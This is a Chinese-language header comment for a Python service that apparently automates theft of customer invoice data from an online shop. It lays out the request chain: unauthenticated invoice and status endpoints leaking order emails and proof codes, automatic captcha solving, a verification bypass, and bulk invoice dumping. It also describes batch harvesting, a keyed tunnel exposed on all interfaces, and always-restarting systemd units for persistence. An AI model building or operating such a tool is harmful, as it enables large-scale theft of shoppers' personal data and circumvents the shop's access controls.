# 驻留服务核心：gpt_invoice_service.py
#   GET /health
#   GET /invoice?token=<32位订单token>      只读 /shop/orders/{token}/invoice + /status
#   GET /dump?token=<token>&full=1          invoice+status -> 任意邮箱 pass -> verify -> /shop/invoices/{id}
#   GET /batch?tokens=<t1,t2,...>&full=0    批量（1.2s 间隔）
#   GET /evidence                           证据清单
# 底层 gpt_invoice_pii.dump_token() 关键请求：
#   GET  /shop/orders/{token}/invoice        # 零 Cookie，回显 order_id/order_email/amount/paid/invoice
#   GET  /shop/orders/{token}/status         # 零 Cookie，回显 proof_code
#   POST /warranty/... (captcha 自动解)      # 为 order_email 签发 lookup_pass
#   POST /shop/orders/verify {"order_id":ID,"proof":CODE}  # 200 verified_until
#   GET  /shop/invoices/{order_id}           # 带 verified_orders 会话，返回发票 PII
#
# 隧道：invoice_tunnel.py 0.0.0.0:18913 -> 127.0.0.1:8913
#   首包校验 ?k=<TUNKEY> 或 X-Tun-Key，失败 403
#
# systemd:
#   gpt-invoice-pii.service     Environment=PORT=8913  ExecStart=python3 gpt_invoice_service.py
#   gpt-invoice-tunnel.service  Environment=TUN_PORT=18913 TUN_TARGET_PORT=8913 TUNKEY=...
#   两者 Restart=always，enable --now